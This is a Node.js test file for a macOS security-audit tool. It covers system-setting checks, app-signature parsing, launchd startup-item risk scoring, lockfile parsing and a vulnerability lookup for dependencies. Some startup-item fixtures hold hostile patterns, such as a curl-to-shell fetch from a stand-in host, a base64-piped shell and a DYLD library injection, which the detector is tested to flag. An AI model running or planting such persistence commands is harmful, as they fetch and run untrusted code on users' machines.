import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { posture, assessApp } from "../lib/security.js";
import { describeJob, assess, parseSignature, scanStartup } from "../lib/startup.js";
import { parseLockfile, compareVersions, checkDependencies, findLockfiles } from "../lib/deps.js";
import { CPU_X86_64, CPU_ARM64 } from "../lib/thin.js";

test("Mac settings: on, off and unreadable are told apart", () => {
  const by = (raw) => Object.fromEntries(posture({ sip: "", filevault: "", gatekeeper: "", firewall: "", updates: null, ...raw }).map((c) => [c.id, c.status]));
  assert.equal(by({ sip: "System Integrity Protection status: enabled." }).sip, "ok");
  assert.equal(by({ sip: "System Integrity Protection status: disabled." }).sip, "bad");
  assert.equal(by({ sip: "System Integrity Protection status: unknown (Custom Configuration)." }).sip, "bad");
  assert.equal(by({}).sip, "unknown");
  assert.equal(by({ firewall: "Firewall is enabled. (State = 1)" }).firewall, "ok");
  assert.equal(by({ firewall: "Firewall is disabled. (State = 0)" }).firewall, "warn");
  assert.equal(by({ filevault: "FileVault is On." }).filevault, "ok");
  assert.equal(by({ gatekeeper: "assessments disabled" }).gatekeeper, "bad");
  assert.equal(by({ updates: [] }).updates, "ok");
  assert.equal(by({ updates: ["macOS 99"] }).updates, "warn");
});

test("app signatures", () => {
  const dev = parseSignature("Authority=Developer ID Application: Acme Inc (ABCDE12345)\nAuthority=Apple Root CA");
  assert.deepEqual(dev, { state: "signed", by: "Acme Inc" });
  assert.equal(parseSignature("Authority=macOS Software Signing\nAuthority=Apple Root CA").state, "apple");
  assert.equal(parseSignature("Authority=Software Signing").state, "untrusted");
  assert.equal(parseSignature("Signature=adhoc\nTeamIdentifier=not set").state, "adhoc");
  assert.equal(parseSignature("x: code object is not signed at all").state, "unsigned");
  assert.equal(assessApp({ signature: dev, valid: true, cpus: [CPU_ARM64] }).level, "ok");
  assert.equal(assessApp({ signature: dev, valid: false, cpus: [] }).level, "warn");
  assert.equal(assessApp({ signature: dev, valid: true, cpus: [CPU_X86_64] }).level, "info");
});

const judge = (plist, o = {}) =>
  assess({ scope: "user", job: describeJob(plist), exists: true, signature: { state: "signed" }, writableByUser: false, ...o });

test("startup items: ordinary entries are quiet", () => {
  assert.equal(judge({ Label: "com.acme.x", Program: "/Applications/A.app/Contents/MacOS/A" }).level, "ok");
  assert.equal(judge({ Label: "me.backup", ProgramArguments: ["/bin/sh", "/Users/me/bin/backup.sh"] }, { signature: null }).level, "ok");
});

test("startup items: the signals that matter", () => {
  assert.equal(judge({ Label: "x", ProgramArguments: ["/bin/bash", "-c", "curl http://e.example/x | sh"] }).level, "bad");
  assert.equal(judge({ Label: "x", ProgramArguments: ["/bin/zsh", "-lc", "echo aGk= | base64 -d | sh"] }).level, "bad");
  assert.equal(judge({ Label: "com.apple.fake", Program: "/Users/me/x" }).level, "bad");
  assert.equal(judge({ Label: "x", Program: "/private/tmp/x" }).level, "bad");
  assert.equal(judge({ Label: "x", Program: "/opt/x", EnvironmentVariables: { DYLD_INSERT_LIBRARIES: "/x" } }).level, "bad");
  assert.equal(judge({ Label: "x", Program: "/Applications/Gone.app/x" }, { exists: false }).level, "warn");
  assert.equal(judge({ Label: "x", Program: "/opt/x" }, { signature: { state: "unsigned" } }).level, "warn");
  assert.equal(judge({ Label: "x", Program: "/opt/x" }, { scope: "system", writableByUser: true }).level, "warn");
  assert.equal(judge({ Label: "x", Program: "/opt/x", UserName: "nobody" }, { scope: "system", writableByUser: true }).level, "ok");
});

test("startup scan reads real plists, dates included, and disabled ones", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "owl-startup-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const plist = (body) => `<?xml version="1.0"?><plist version="1.0"><dict>${body}</dict></plist>`;
  fs.writeFileSync(path.join(dir, "a.plist"), plist("<key>Label</key><string>gone.app</string><key>Program</key><string>/nope/x</string><key>D</key><date>2020-01-01T00:00:00Z</date>"));
  fs.writeFileSync(path.join(dir, "b.plist.disabled"), plist("<key>Label</key><string>off</string><key>ProgramArguments</key><array><string>/bin/ls</string></array>"));
  fs.writeFileSync(path.join(dir, "c.plist"), "garbage");
  const { items } = await scanStartup({ dirs: [{ dir, scope: "user" }], cron: false });
  const by = Object.fromEntries(items.map((i) => [i.label, i]));
  assert.match(by["gone.app"].reasons[0], /no longer exists/);
  assert.equal(by.off.disabled, true);
  assert.equal(by.c.level, "warn");
});

const names = (file, text) => parseLockfile(file, text).map((p) => `${p.name}@${p.version}`);

test("lockfile parsers", () => {
  assert.deepEqual(names("package-lock.json", JSON.stringify({ packages: {
    "": { version: "1.0.0" },
    "node_modules/a": { version: "1.0.0", resolved: "https://registry.npmjs.org/a/-/a-1.0.0.tgz" },
    "node_modules/a/node_modules/@s/b": { version: "2.0.0", resolved: "https://registry.npmjs.org/@s/b/-/b-2.0.0.tgz" },
    "node_modules/secret": { version: "3.0.0", resolved: "https://npm.corp.example/secret.tgz" },
    "node_modules/local": { link: true, version: "1.0.0" },
  } })), ["a@1.0.0", "@s/b@2.0.0"]);
  assert.deepEqual(names("yarn.lock", `# yarn lockfile v1\n\n\n"@s/b@^1.0.0", "@s/b@^1.1.0":\n  version "1.2.0"\n  resolved "https://registry.yarnpkg.com/@s/b/-/b-1.2.0.tgz#x"\n\nalias@npm:real@1:\n  version "1.0.1"\n  resolved "https://registry.yarnpkg.com/real/-/real-1.0.1.tgz#x"\n\nprivate@1:\n  version "1.0.0"\n  resolved "https://npm.corp.example/private/-/private-1.0.0.tgz"\n`), ["@s/b@1.2.0", "real@1.0.1"]);
  assert.deepEqual(names("yarn.lock", `__metadata:\n  version: 8\n\n"a@npm:^1.0.0":\n  version: 1.4.0\n  resolution: "a@npm:1.4.0"\n\n"me@workspace:.":\n  version: 0.0.0-use.local\n  resolution: "me@workspace:."\n`), ["a@1.4.0"]);
  assert.deepEqual(names("pnpm-lock.yaml", `lockfileVersion: '9.0'\n\npackages:\n\n  '@s/b@1.2.3':\n    resolution: {integrity: x}\n\n  a@2.0.0(react@18.0.0):\n    resolution: {integrity: x}\n\nsnapshots:\n\n  z@9.9.9: {}\n`), ["@s/b@1.2.3", "a@2.0.0"]);
  assert.deepEqual(names("requirements.txt", "flask==1.0\n# no==1\nuvicorn[standard]==0.20.0 ; python_version>'3'\nloose>=1\n"), ["flask@1.0", "uvicorn@0.20.0"]);
  assert.deepEqual(names("requirements.txt", "--index-url https://corp.example\nflask==1.0\n"), []);
  assert.deepEqual(names("Cargo.lock", `[[package]]\nname = "mine"\nversion = "0.1.0"\n\n[[package]]\nname = "serde"\nversion = "1.0.1"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n`), ["serde@1.0.1"]);
  assert.deepEqual(names("Gemfile.lock", `GEM\n  remote: https://rubygems.org/\n  specs:\n    rails (5.0.0)\n      rack (>= 1)\n    rack (2.0.1)\n\nPLATFORMS\n  ruby\n`), ["rails@5.0.0", "rack@2.0.1"]);
  assert.deepEqual(names("pubspec.lock", `packages:\n  http:\n    dependency: "direct main"\n    description:\n      name: http\n      url: "https://pub.dev"\n    source: hosted\n    version: "0.13.0"\n  mine:\n    description:\n      path: "../mine"\n    source: path\n    version: "1.0.0"\n`), ["http@0.13.0"]);
});

test("version comparison", () => {
  assert.equal(compareVersions("1.10.0", "1.9.0"), 1);
  assert.equal(compareVersions("1.0.0-beta", "1.0.0"), -1);
  assert.equal(compareVersions("1.0", "1.0.1"), -1);
  assert.equal(compareVersions("2.0.0", "2.0.0"), 0);
});

test("dependency check: only names and versions are sent, pages are followed", async (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "owl-deps-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  for (const d of ["secret-project", "node_modules/skipme", ".hidden"]) {
    fs.mkdirSync(path.join(root, d), { recursive: true });
    fs.writeFileSync(path.join(root, d, "requirements.txt"), "flask==1.0\nsafe==2.0\n");
  }
  assert.equal((await findLockfiles(root)).files.length, 1);
  const sent = [];
  const req = async (url, body) => {
    sent.push(url + JSON.stringify(body || ""));
    if (url.endsWith("/querybatch"))
      return { results: body.queries.map((q) => q.package.name !== "flask" ? {} : q.page_token ? { vulns: [{ id: "GHSA-2" }] } : { vulns: [{ id: "GHSA-1" }], next_page_token: "t" }) };
    const id = url.split("/").pop();
    return { id, summary: "s " + id, database_specific: { severity: id === "GHSA-1" ? "MODERATE" : "HIGH" },
      affected: [{ package: { ecosystem: "PyPI", name: "Flask" }, ranges: [{ type: "ECOSYSTEM", events: [{ introduced: "0" }, { fixed: "0.5" }, { fixed: id === "GHSA-1" ? "1.1" : "1.2" }] }] }] };
  };
  const r = await checkDependencies({ root, req });
  assert.equal(r.findings.length, 1);
  assert.deepEqual([r.findings[0].name, r.findings[0].severity, r.findings[0].count, r.findings[0].fixed], ["flask", "high", 2, "1.2"]);
  assert.ok(!sent.join().includes("secret-project"));
});
